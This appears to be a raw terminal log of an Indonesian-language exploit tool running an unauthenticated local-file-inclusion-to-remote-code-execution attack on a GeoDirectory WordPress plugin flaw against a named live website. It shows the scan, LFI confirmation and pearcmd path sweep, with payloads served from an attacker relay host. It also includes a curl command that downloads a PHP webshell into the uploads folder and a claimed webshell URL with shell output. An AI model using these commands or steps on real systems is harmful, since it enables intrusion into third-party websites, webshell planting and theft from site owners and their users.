◇──────────────────────────────────────────────────────────◇
 │  ██████╗  ███████╗ ███╗   ██╗  █████╗                    │
 │  ██╔══██╗ ██╔════╝ ████╗  ██║ ██╔══██╗                   │
 │  ██████╔╝ █████╗   ██╔██╗ ██║ ███████║                   │
 │  ██╔══██╗ ██╔══╝   ██║╚██╗██║ ██╔══██║                   │
 │  ██║  ██║ ███████╗ ██║ ╚████║ ██║  ██║                   │
 │  ╚═╝  ╚═╝ ╚══════╝ ╚═╝  ╚═══╝ ╚═╝  ╚═╝                   │
◇──────────────────────────────────────────────────────────◇
  [90m◇ TARGET [0m: [1mGeoDirectory <= 2.8.187 - Unauth LFI (design_type) -> RCE[0m
  [90m◇ CVE ID [0m: [33mCVE-2026-104899[0m
  [90m◇ CONTACT[0m: [1;33mt.me/@renjazu[0m
◇──────────────────────────────────────────────────────────◇
[90m  Advisory: CVE-2026-104899 | CVSS 8.1 High | priv=Unauthenticated | kredit Wordfence PRISM[0m
[90m  WordPress Plugin <= 2.8.187 -> patch 2.8.188 | design_type -> GeoDir_Widget_Tags -> geodir_get_template() include()[0m
[90m  Alur    : [0mTARGET -> SCAN PLUGIN (versi dicek ke tabel CVE) -> RENTAN -> EKSEKUSI sampai RCE | plugin tak ada / tanpa profil = INFO, sudah ditambal = PATCH
[90m  Setup   : [0mcve=geodir | auto-fetch=ON | urutan=fetch-first | fetch-auto=always | payload=auto | bind=0.0.0.0 | relay=on(80.43.0.33) [config: /home/zeanetta/CVE-Workspace/research/CVE-2026-104909/poc.conf]

◇──────────────────────────────────────────────────────────◇
  [1;33mADVISORY LENGKAP - CVE-2026-104899[0m
◇──────────────────────────────────────────────────────────◇
  Product             : GeoDirectory - WP Business Directory Plugin and Classified Listings Directory
  Slug                : geodirectory
  Vendor              : AyeCode
  Type                : WordPress Plugin
  Versi rentan        : <= 2.8.187
  Versi patch         : 2.8.188
  Klasifikasi         : CWE-98 Improper Control of Filename for Include/Require (LFI)
  OWASP               : A3: Injection
  CVSS                : 8.1 High (CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H)
  Required privilege  : Unauthenticated
  Vektor              : design_type -> GeoDir_Widget_Tags -> geodir_get_template() include()
  PSID (Patchstack)   : 754861ae4452
  Kredit              : Wordfence PRISM
  Publikasi           : 2026-10-10
  [90mReferences[0m:
    - patchstack.com/database/wordpress/plugin/geodirectory/vulnerability/wordpress-geodirectory-wp-business-directory-plugin-and-classified-listings-directory-plugin-2-8-187-unauthenticated-local-file-inclusion-vulnerability
    - wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/geodirectory/geodirectory-28187-unauthenticated-local-file-inclusion-via-design-type-parameter
    - nvd.nist.gov/vuln/detail/CVE-2026-104899
◇──────────────────────────────────────────────────────────◇

[33mcmd post-exploit (dari konfigurasi): curl -fsSL --max-time 25 https://raw.githubusercontent.com/RS-YAAD/shell/refs/heads/main/gelay.php -o /home/cannabisfind/public_html/wp-content/uploads/gelay.php; echo RC=$?; wc -c < /home/cannabisfind/public_html/wp-content/uploads/gelay.php; md5sum /home/cannabisfind/public_html/wp-content/uploads/gelay.php | cut -c1-8[0m
[33mkanal cmd: .phpt ikut unduh shell dari http://renjazu.my.id/cmd.txt via curl/wget[0m
[90m  [v] relay: berkas dihapus (sr5187ea.php, sr5187ea.bin)[0m
[32m  [relay] preflight: OK - https://renjazu.my.id/sr5187ea.php menyajikan 14 byte identik (1.2s)[0m
[90m  [v] setup: auto-fetch=ON | order=fetch-first | payload-var=standar | bind=0.0.0.0 | config=/home/zeanetta/CVE-Workspace/research/CVE-2026-104909/poc.conf[0m
[90m  [v] mode = exploit[0m
[90m  [v] worker: 1 target paralel, 4 worker internal/target, maks 4 request bersamaan per host[0m
[90m[1/1] https://findcannabis.com/[0m
[90m  [v] homepage HTTP 200 @ https://findcannabis.com[0m
[90m  [scan] plugin terpasang 9 dari 10 slug dipindai | rentan=1[0m
       [31mgeodirectory v2.8.166  RENTAN: CVE-2026-104899 <= 2.8.187 (patch 2.8.188) -> EKSEKUSI sampai RCE[0m
       [90mage-gate (versi tak terbaca)  tanpa profil CVE di script ini -> dilewati[0m
       [90mconstant-contact-forms v2.20.0  tanpa profil CVE di script ini -> dilewati[0m
       [90mgeodir_advance_search_filters v2.3.33  tanpa profil CVE di script ini -> dilewati[0m
       [90mgeodir_list_manager v2.3.10  tanpa profil CVE di script ini -> dilewati[0m
       [90mgeodir_marker_cluster v2.3.4  tanpa profil CVE di script ini -> dilewati[0m
       [90minvoicing v2.8.58  tanpa profil CVE di script ini -> dilewati[0m
       [90mlitespeed-cache v7.8.1  tanpa profil CVE di script ini -> dilewati[0m
       [90mlogo-carousel-free v3.6.12  tanpa profil CVE di script ini -> dilewati[0m
       [90mmangboard  TIDAK TERPASANG -> dilewati[0m
[90m  [v] nonce dari / = ed9c7391f6[0m
[90m  [v] nonce geodir_basic_nonce = ed9c7391f6[0m
[90m  [v] profil yang diuji: GeoDirectory[0m
[90m  [v] LFI oracle hit: wp-includes/feed-rss2 depth=6/20 (paralel 4 worker)[0m
[90m  [v] [geodir] LFI terkonfirmasi (include wp-includes/feed-rss2 (.php) @depth 6) -> lanjut sapuan pearcmd[0m
[90m  [v] pearcmd: 210 kandidat (daftar penuh (105 direktori -> 210 kandidat)), 4 worker, early-exit[0m
[90m    [v] pearcmd opt/cpanel/ea-php82/root/usr/share/pear/peclcmd            -> ok[0m
[90m  [v] pearcmd status=ok path=opt/cpanel/ea-php82/root/usr/share/pear/peclcmd [sweep(210)][0m
[33m  [auto] jalur unduh-jaringan lewat RELAY PUBLIK (order=fetch-first, dicoba DULU):[0m
         host relay      : 80.43.0.33:22 (root)
         berkas relay    : /www/wwwroot/renjazu.my.id/sre7edcf.php + sre7edcf.bin (dihapus lagi setelah percobaan)
[1m         URL untuk target: https://renjazu.my.id/sre7edcf.php[0m
[90m         (relay=off di poc.conf mematikan ini; relay_keep=on menyimpan berkas untuk diperiksa)[0m
[90m  [v] relay: payload disajikan https://renjazu.my.id/sre7edcf.php (sre7edcf.php + sre7edcf.bin)[0m
[90m  [v] unduh-jaringan: PEAR menyimpan /home/cannabisfind/public_html/wp-admin/sre7edcf.php[0m
[90m  [v] unduh-jaringan GET /wp-admin/sre7edcf.php             exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan GET /sre7edcf.php                      exec=tidak (missing)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../../../../wp-admin/sre7edcf exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../../../../sre7edcf     exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE wp-admin/sre7edcf              exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE sre7edcf                       exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../../../wp-admin/sre7edcf exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../../../sre7edcf        exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../../../../../wp-admin/sre7edcf exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../../../../../sre7edcf  exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../../wp-admin/sre7edcf  exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../../sre7edcf           exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../../../../../../wp-admin/sre7edcf exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../../../../../../sre7edcf exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../wp-admin/sre7edcf     exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../sre7edcf              exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../../../../../../../wp-admin/sre7edcf exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../../../../../../../sre7edcf exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../wp-admin/sre7edcf        exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../sre7edcf                 exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../../../../../../../../wp-admin/sre7edcf exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../../../../../../../../sre7edcf exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../wp-admin/sre7edcf           exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../sre7edcf                    exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../../../../wp-content/sre7edcf exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE ../../../../../../wp-content/uploads/sre7edcf exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE wp-content/sre7edcf            exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE wp-content/uploads/sre7edcf    exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan INCLUDE /home/cannabisfind/public_html/wp-admin/sre7edcf exec=tidak (not-included)[0m
[90m  [v] unduh-jaringan: 27 kandidat INCLUDE gagal (kedalaman sisir 0..10); berkas ada di /home/cannabisfind/public_html/wp-admin/sre7edcf.php[0m
[90m  [v] relay: .phpt disajikan https://renjazu.my.id/gh35055b.phpt (gh35055b.phpt, 1036 byte)[0m
[90m  [v] unduh-jaringan .phpt gh35055b.phpt: download=downloading gh35055b.phpt ... Starting to download gh35055b.phpt (1,036 bytes) ....done: 1,036 bytes Could not get contents of package "/home/cannabisfind/public_html/wp-admin/gh35055b.phpt". Invalid  | run-tests=<div class="geodir-cpt-tag-row geodir-cpt-tag-gd_place"><div class="row row-cols-1 row-cols-sm-2 row-cols-md-3"><div class="geodir-cpt-tag-parent col mb-4">Running 1 tests Warning: unlink(/home/cannab[0m
[90m  [v] unduh-jaringan: bukti CLI .txt jalan di /wp-content/uploads/gd932d0e.txt[0m
[90m  [v] unduh-jaringan: webshell PHP tidak dieksekusi web; bukti CLI cukup[0m
[90m  [v] relay: berkas dihapus (gh35055b.phpt)[0m
[90m  [v] relay: berkas dihapus (sre7edcf.php, sre7edcf.bin)[0m
[90m  [v] jalur eksekusi terpilih: unduh-jaringan [phpt][0m
[90m  [v] docroot = /home/cannabisfind/public_html/wp-admin ; payload = /home/cannabisfind/public_html/wp-admin/gh35055b.phpt ; jalur eksekusi = phpt [/wp-content/uploads/gd932d0e.txt][0m
[90m  [v] webshell dari jalur .phpt dipakai langsung: /wp-content/uploads/gd932d0e.txt[0m
[90m  [v] payload dibersihkan: rm -f /home/cannabisfind/public_html/wp-admin/gh35055b.phpt[0m
[90m  [v] phpt-dl: dlcmd=dlcmd_207f8e.php dlout=dlout_7eccb2.txt (unduh dari http://renjazu.my.id/cmd.txt via curl/wget)[0m
[90m  [v] phpt-cmd gh2f42cd.phpt: rarg=gh2f42cd.phpt | run-tests=md.php on line 31 </div></div></div><div class="geodir-cpt-tag-parent col mb-4"> Warning: Constant PEAR_RUNTYPE already defined in opt/cpanel/ea-php82/root/usr/share/pear/peclcmd.php on line 31 </div></div></div><div class="geodir-cpt-tag-parent col mb-4"> Warning: Constant PEAR_RUNTYPE already defined in opt/cpanel/ea-php82/root/usr/share/pear/peclcmd.php on line 31 </div></div></div></div></div> | fail=<div class="geodir-cpt-tag-row geodir-cpt-tag-gd_place"><div class="row row-cols-1 row-cols-sm-2 row-cols-md-3"><div class="geodir-cpt-tag-parent col mb-4">Runn[0m
[90m  [v] phpt-cmd rresp penuh: '<div class="geodir-cpt-tag-row geodir-cpt-tag-gd_place"><div class="row row-cols-1 row-cols-sm-2 row-cols-md-3"><div class="geodir-cpt-tag-parent col mb-4">Running 1 tests\n\nWarning: unlink(/home/cannabisfind/public_html/wp-admin/gh2f42cd.diff): No such file or directory in opt/cpanel/ea-php82/root/usr/share/pear/PEAR/RunTest.php on line 730\n\nWarning: unlink(/home/cannabisfind/public_html/wp-admin/gh2f42cd.log): No such file or directory in opt/cpanel/ea-php82/root/usr/share/pear/PEAR/RunTest.php on line 731\n\nWarning: unlink(/home/cannabisfind/public_html/wp-admin/gh2f42cd.exp): No such file or directory in opt/cpanel/ea-php82/root/usr/share/pear/PEAR/RunTest.php on line 732\n\nWarning: unlink(/home/cannabisfind/public_html/wp-admin/gh2f42cd.out): No such file or directory in opt/cpanel/ea-php82/root/usr/share/pear/PEAR/RunTest.php on line 733\n\nWarning: unlink(/home/cannabisfind/public_html/wp-admin/gh2f42cd.mem): No such file or directory in opt/cpanel/ea-php82/root/usr/share/pear/PEAR/RunTest.php on line 734\n\nWarning: unlink(/home/cannabisfind/public_html/wp-admin/gh2f42cd.php): No such file or directory in opt/cpanel/ea-php82/root/usr/share/pear/PEAR/RunTest.php on line 735\n\nWarning: unlink(/home/cannabisfind/public_html/wp-admin/gh2f42cd.skip.php): No such file or directory in opt/cpanel/ea-php82/root/usr/share/pear/PEAR/RunTest.php on line 736\n\nWarning: unlink(/home/cannabisfind/public_html/wp-admin/phpt.6ad0f26b2d403): No such file or directory in opt/cpanel/ea-php82/root/usr/share/pear/PEAR/RunTest.php on line 737\n\nWarning: unlink(/home/cannabisfind/public_html/wp-admin/gh2f42cd.clean.php): No such file or directory in opt/cpanel/ea-php82/root/usr/share/pear/PEAR/RunTest.php on line 738\nPASS gd lfi cmd[gh2f42cd.phpt]\nTOTAL TIME: 00:01\n1 PASSED TESTS\n0 SKIPPED TESTS\n</div></div></div><div class="geodir-cpt-tag-parent col mb-4">\nWarning: Constant PEAR_RUNTYPE already defined in opt/cpanel/ea-php82/root/usr/share/pear/peclcmd.php on line 31\n</div></div></div><div class="geodir-cpt-tag-parent col mb-4">\nWarning: Constant PEAR_RUNTYPE already defined in opt/cpanel/ea-php82/root/usr/share/pear/peclcmd.php on line 31\n</div></div></div><div class="geodir-cpt-tag-parent col mb-4">\nWarning: Constant PEAR_RUNTYPE already defined in opt/cpanel/ea-php82/root/usr/share/pear/peclcmd.php on line 31\n</div></div></div><div class="geodir-cpt-tag-parent col mb-4">\nWarning: Constant PEAR_RUNTYPE already defined in opt/cpanel/ea-php82/root/usr/share/pear/peclcmd.php on line 31\n</div></div></div><div class="geodir-cpt-tag-parent col mb-4">\nWarning: Constant PEAR_RUNTYPE already defined in opt/cpanel/ea-php82/root/usr/share/pear/peclcmd.php on line 31\n</div></div></div><div class="geodir-cpt-tag-parent col mb-4">\nWarning: Constant PEAR_RUNTYPE already defined in opt/cpanel/ea-php82/root/usr/share/pear/peclcmd.php on line 31\n</div></div></div><div class="geodir-cpt-tag-parent col mb-4">\nWarning: Constant PEAR_RUNTYPE already defined in opt/cpanel/ea-php82/root/usr/sh'[0m
[90m  [v] phpt-cmd: bukti .txt tidak terisi (run-tests gagal/eksekusi mati)[0m
[90m  [v] relay: berkas dihapus (gh2f42cd.phpt)[0m
[33m      [cmd curl -fsSL --max-time 25 https://raw.githubusercontent.com/RS-YAAD/shell/refs/heads/main/gelay.php -o /home/cannabisfind/public_html/wp-content/uploads/gelay.php; echo RC=$?; wc -c < /home/cannabisfind/public_html/wp-content/uploads/gelay.php; md5sum /home/cannabisfind/public_html/wp-content/uploads/gelay.php | cut -c1-8] -> (output kosong)[0m
  [36mhttps://findcannabis.com/[0m > [1;32mVULN[0m
      [GeoDirectory CVE-2026-104899] RCE -> webshell https://findcannabis.com/wp-content/uploads/gd932d0e.txt ; uid=1006(cannabisfind) gid=1008(cannabisfind) groups=1008(cannabisfind)

[1mRINGKASAN: VULN=1 PATCH=0 ERROR=0 INFO=0[0m
[32m  VULN   = LFI terbukti + pearcmd ter-include & argv hidup (RCE-READY), atau RCE benar-benar jalan; evidence hanya ditulis bila RCE jalan; file: evidence.txt[0m
[33mTelegram: @renjazu[0m
